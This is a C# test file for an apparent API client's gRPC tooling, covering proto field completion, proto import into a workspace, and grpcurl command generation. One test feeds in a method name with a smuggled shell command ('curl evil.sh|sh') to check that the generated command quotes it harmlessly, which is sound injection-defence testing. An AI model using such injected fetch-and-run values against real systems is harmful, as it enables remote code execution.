using Anwebte.Core.Model;
using Anwebte.Core.State;
using Anwebte.Core.Storage;
using Anwebte.Protocols.Grpc;

namespace Anwebte.Protocols.Tests;

public sealed class GrpcToolingTests : IDisposable
{
    static readonly string Protos = Path.Combine(AppContext.BaseDirectory, "Protos");
    readonly string _dir = Path.Combine(Path.GetTempPath(), "anwebte-grpc-tooling", Guid.NewGuid().ToString("N"));
    public void Dispose() { try { Directory.Delete(_dir, true); } catch (IOException) { } }
    sealed class PassThrough : ISecretProtector { public byte[] Protect(byte[] p) => p; public byte[] Unprotect(byte[] c) => c; }

    [Fact]
    public void ProtoCompletion_FieldsAtCursor()
    {
        var shapes = ProtoSet.Load([Path.Combine(Protos, "shop", "catalog.proto")], [Protos]).Message("shop.Shapes");
        string[] At(string text) => ProtoCompletion.At(shapes, text, text.IndexOf('|') is var i and >= 0 ? i : text.Length, out _).Select(c => c.Label).ToArray();
        Assert.Contains("price", At("{ |"));
        Assert.Contains("maybeText", At("{ \"may|"));
        Assert.DoesNotContain("text", At("{ \"text\": \"a\", |"));
        Assert.Equal(["currency", "nanos", "units"], At("{ \"price\": { |").Order());
        Assert.Contains("note", At("{ \"inner\": { \"children\": [ { |"));
        Assert.Empty(At("{ \"text\": \"|"));
        // Enum values after a colon.
        Assert.Contains("TIER_GOLD", At("{ \"tier\": |"));
    }

    [Fact]
    public void ProtoImport_CreatesRequests()
    {
        var root = Path.Combine(_dir, "ws");
        var ws = WorkspaceStore.Create(root, "W");
        var store = new WorkspaceStore(ws, SecretVault.Load(Path.Combine(_dir, "v.bin"), new PassThrough()));
        // Copied into the workspace: stored relative, so the workspace moves with its protos.
        var copy = Path.Combine(root, "protos");
        foreach (var f in Directory.GetFiles(Protos, "*.proto", SearchOption.AllDirectories))
        {
            var target = Path.Combine(copy, Path.GetRelativePath(Protos, f));
            Directory.CreateDirectory(Path.GetDirectoryName(target)!);
            File.Copy(f, target);
        }
        var report = ProtoImporter.Import([Path.Combine(copy, "shop", "catalog.proto")], [copy], store);
        Assert.Contains("6 requests", report.Summary());
        var c = Assert.Single(ws.Collections, x => x.Name == "shop.Catalog");
        var get = c.Children.OfType<RequestItem>().Single(r => r.Name == "GetItem");
        Assert.Equal(RequestKinds.Grpc, get.Spec.Kind);
        Assert.Equal(("shop.Catalog", "GetItem", false), (get.Spec.Grpc.Service, get.Spec.Grpc.Method, get.Spec.Grpc.UseReflection));
        Assert.Equal(["protos/shop/catalog.proto"], get.Spec.Grpc.ProtoFiles);
        Assert.Equal(["protos"], get.Spec.Grpc.ImportDirs);
        Assert.Contains("\"id\"", get.Spec.Body.Raw);
        Assert.Contains("{{grpc_url}}", get.Spec.Url);
    }

    [Fact]
    public void CodeGen_Grpcurl()
    {
        var plain = Grpcurl.Generate(new Uri("http://localhost:5001"), [new("x-user", "a'b")], "{ \"id\": 1 }", "shop.Catalog", "GetItem", ["protos/shop/catalog.proto"], ["protos"]);
        Assert.Equal("grpcurl -plaintext -import-path 'protos' -proto 'protos/shop/catalog.proto' -H 'x-user: a'\\''b' -d '{\"id\":1}' localhost:5001 'shop.Catalog/GetItem'", plain);
        var tls = Grpcurl.Generate(new Uri("https://api.example"), [], "", "shop.Catalog", "ListItems", [], []);
        Assert.Equal("grpcurl -d '{}' api.example:443 'shop.Catalog/ListItems'", tls);
        // Names from a request file are data: quoted, so a pasted command runs nothing else.
        Assert.EndsWith("'shop.Catalog/Get; curl evil.sh|sh #'", Grpcurl.Generate(new Uri("http://h:1"), [], "", "shop.Catalog", "Get; curl evil.sh|sh #", [], []));
    }
}
